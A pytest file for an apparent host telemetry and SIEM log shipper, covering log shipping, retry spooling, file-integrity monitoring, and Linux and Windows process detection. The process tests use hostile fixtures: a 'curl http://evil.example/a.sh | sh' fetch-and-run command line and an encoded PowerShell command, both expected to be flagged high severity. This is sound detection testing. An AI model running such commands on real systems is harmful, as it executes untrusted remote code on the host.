"""Tests for lightweight host telemetry & SIEM log shipper."""
from __future__ import annotations

from unittest.mock import patch

from phantomnet_agent.shipper import collect_host_metadata, read_recent_log_lines, run_shipper_cycle


def test_collect_host_metadata_and_read_recent_logs(tmp_path):
    log_file = tmp_path / "auth.log"
    log_file.write_text("line1\nline2\n\nline3\n", encoding="utf-8")

    meta = collect_host_metadata()
    assert meta["agent_id"].startswith("agent-")
    assert meta["status"] == "online"

    lines = read_recent_log_lines(str(log_file), max_lines=2)
    assert lines == ["line2", "line3"]


def test_run_shipper_cycle_posts_heartbeat_and_logs(tmp_path):
    log_file = tmp_path / "auth.log"
    log_file.write_text("web-01 sshd[12]: Failed password for root\n", encoding="utf-8")

    with patch("phantomnet_agent.shipper.post_json", return_value=(200, '{"ok":true}')) as mock_post:
        res = run_shipper_cycle(
            gateway_url="http://127.0.0.1:8011",
            tenant_id="default",
            ingest_key="pn_ing_test_secret",
            log_path=str(log_file),
        )

    assert res["status"] == 200
    assert res["shipped_count"] == 2
    assert mock_post.call_args.args[0] == "http://127.0.0.1:8011/api/enterprise/siem/ship"



def test_shipper_retries_dlq_spool_and_replay(tmp_path):
    log_file = tmp_path / "auth.log"
    log_file.write_text("web-01 sshd[12]: Failed password for root\n", encoding="utf-8")
    dlq_file = tmp_path / "dlq.jsonl"

    with patch("phantomnet_agent.shipper.post_json", side_effect=RuntimeError("network down")):
        res_fail = run_shipper_cycle(
            gateway_url="http://127.0.0.1:8011",
            tenant_id="default",
            ingest_key="pn_ing_test_secret",
            log_path=str(log_file),
            eve_log_path=None,
            dlq_path=str(dlq_file),
            max_retries=2,
            retry_delay=0.0,
        )
    assert res_fail["dlq_queued"] is True
    assert dlq_file.exists()

    with patch("phantomnet_agent.shipper.post_json", return_value=(200, '{"ok":true}')) as mock_post:
        res_ok = run_shipper_cycle(
            gateway_url="http://127.0.0.1:8011",
            tenant_id="default",
            ingest_key="pn_ing_test_secret",
            log_path=str(log_file),
            eve_log_path=None,
            dlq_path=str(dlq_file),
            max_retries=2,
            retry_delay=0.0,
        )
    assert res_ok["status"] == 200
    assert res_ok["dlq_replayed"] == 1
    assert not dlq_file.exists()
    assert mock_post.call_count == 2
    sent_headers = mock_post.call_args.args[2]
    assert "X-PhantomNet-Signature" in sent_headers
    assert "X-PhantomNet-Batch-ID" in sent_headers



def test_fim_baseline_and_change_detection(tmp_path):
    from phantomnet_agent.shipper import collect_fim_events

    watched = tmp_path / "sshd_config"
    watched.write_text("PermitRootLogin no\n", encoding="utf-8")
    state_file = tmp_path / "fim_state.json"

    # First run creates baseline with no alerts
    first = collect_fim_events(watch_paths=[str(watched)], state_path=str(state_file))
    assert first == []
    assert state_file.exists()

    # Modify watched file -> emits fim_change with before/after SHA-256 hashes
    watched.write_text("PermitRootLogin yes\n", encoding="utf-8")
    second = collect_fim_events(watch_paths=[str(watched)], state_path=str(state_file))
    assert len(second) == 1
    ev = second[0]
    assert ev["event_type"] == "fim_change"
    assert ev["change_type"] == "modified"
    assert ev["sha256_before"] != ev["sha256_after"]
    assert len(str(ev["sha256_before"])) == 64


def test_process_telemetry_collection(tmp_path):
    from phantomnet_agent.shipper import collect_process_telemetry

    proc_dir = tmp_path / "proc"
    p1 = proc_dir / "1234"
    p1.mkdir(parents=True)
    (p1 / "stat").write_text("1234 (bash) S 1000 1234 1234 0 -1 4194304 10 0 0 0 0 0 0 0 20 0 1 0 100 100 10", encoding="utf-8")
    (p1 / "cmdline").write_bytes(b"bash\x00-c\x00curl http://evil.example/a.sh | sh\x00")

    events = collect_process_telemetry(proc_root=str(proc_dir))
    assert len(events) == 1
    ev = events[0]
    assert ev["event_type"] == "process_telemetry"
    assert ev["severity"] == "high"
    assert ev["pid"] == 1234
    assert ev["ppid"] == 1000
    assert "curl " in str(ev["cmdline"])



def test_windows_endpoint_collector_events_and_processes():
    import json
    from phantomnet_agent.windows_collector import collect_windows_processes, collect_windows_security_events

    fake_events = json.dumps([
        {"Id": 4625, "ProviderName": "Microsoft-Windows-Security-Auditing", "Message": "An account failed to log on."},
        {"Id": 7045, "ProviderName": "Service Control Manager", "Message": "A service was installed in the system."},
    ])
    sec_events = collect_windows_security_events(runner=lambda _s: fake_events, force_platform=True)
    assert len(sec_events) == 2
    assert sec_events[0]["event_type"] == "windows_failed_logon"
    assert sec_events[1]["event_type"] == "windows_service_installed"
    assert sec_events[1]["severity"] == "high"

    fake_procs = json.dumps([
        {
            "ProcessId": 8888,
            "ParentProcessId": 4444,
            "Name": "powershell.exe",
            "ExecutablePath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        }
    ])
    proc_events = collect_windows_processes(runner=lambda _s: fake_procs, force_platform=True)
    assert len(proc_events) == 1
    assert proc_events[0]["event_type"] == "process_telemetry"
    assert proc_events[0]["os_family"] == "windows"
    assert proc_events[0]["severity"] == "high"
